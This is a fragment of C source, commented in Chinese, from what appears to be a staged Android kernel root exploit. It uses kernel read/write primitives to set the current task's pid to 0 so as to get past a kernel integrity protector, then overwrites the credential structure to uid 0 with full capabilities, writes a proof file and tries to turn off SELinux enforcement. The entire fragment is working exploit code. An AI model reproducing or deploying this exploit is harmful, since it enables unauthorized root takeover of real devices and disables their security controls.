        /* ---------- 阶段 6 v8：pid=0 技巧（HKIP 对 pid==0 一律放行）→ 直接改 cred 为 uid 0 + 满 caps ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          LOG("[*] stage6: task=%016llx/%016llx pid=%d", (unsigned long long)taskp,
              (unsigned long long)taskp2, mypid);
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL)) return 27;
          uint64_t credp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          /* 1) task->pid = 0 (在 task_struct 0x7b0) */
          uint32_t zero = 0;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + 0x7b0), &zero, 4) != 4) return 29;
          uint32_t pidback = 0xffffffffU;
          noh_kread(hfd, (uintptr_t)(taskp + 0x7b0), &pidback, 4);
          LOG("[*] stage6: task->pid set to %u (readback=%u)", 0u, (unsigned)pidback);
          if (pidback != 0) return 30;
          /* 2) cred: uid..fsgid=0, caps full */
          uint32_t ids[8];
          memset(ids, 0, sizeof(ids));
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x04), ids, 32) != 32) return 31;
          uint64_t z64 = 0, full = 0x7fffffffffULL;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x28), &z64, 8) != 8) return 32;    /* cap_inheritable */
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x30), &full, 8) != 8) return 33;   /* cap_permitted */
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full, 8) != 8) return 34;   /* cap_effective */
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full, 8) != 8) return 35;   /* cap_bset */
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x48), &z64, 8) != 8) return 36;    /* cap_ambient */
          uid_t u = getuid(); uid_t e = geteuid(); gid_t g = getgid(); gid_t ge = getegid();
          LOG("[*] stage6: cred patched -> uid=%u euid=%u gid=%u egid=%u", (unsigned)u, (unsigned)e, (unsigned)g, (unsigned)ge);
          if (u == 0 && e == 0 && g == 0 && ge == 0) {
            uid0 = 1;
            /* 证明：建 root 文件 */
            int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            int pfe = errno;
            if (pf >= 0) {
              const char *m = "uid0 via pid=0 trick + cred patch\n";
              ssize_t w = write(pf, m, strlen(m)); (void)w;
              close(pf);
            }
            struct stat st;
            int sret = stat("/data/local/tmp/stage6_proof.txt", &st);
            LOG("[*] stage6: proof open=%d(e%d) stat=%d uid=%u", pf, pfe, sret, sret == 0 ? (unsigned)st.st_uid : 0u);
            /* 试试 setenforce */
            int efd = open("/sys/fs/selinux/enforce", O_WRONLY|O_CLOEXEC);
            ssize_t ew = -1; int e_we = 0;
            if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); e_we = errno; close(efd); }
            LOG("[*] stage6: setenforce open=%d write=%zd(e%d)", efd, ew, e_we);
            /* 试试读 /proc/self/status Uid 行 */
            int sf = open("/proc/self/status", O_RDONLY|O_CLOEXEC);
            char sb[256]; memset(sb, 0, sizeof(sb));
            if (sf >= 0) { ssize_t sr = read(sf, sb, 255); (void)sr; close(sf); }
            LOG("[*] stage6: status snippet: %.60s", sb);
            LOG("[+] stage6: UID=0 OK (pid=0 trick)");
            return 0;
          }
          return 175;
        }
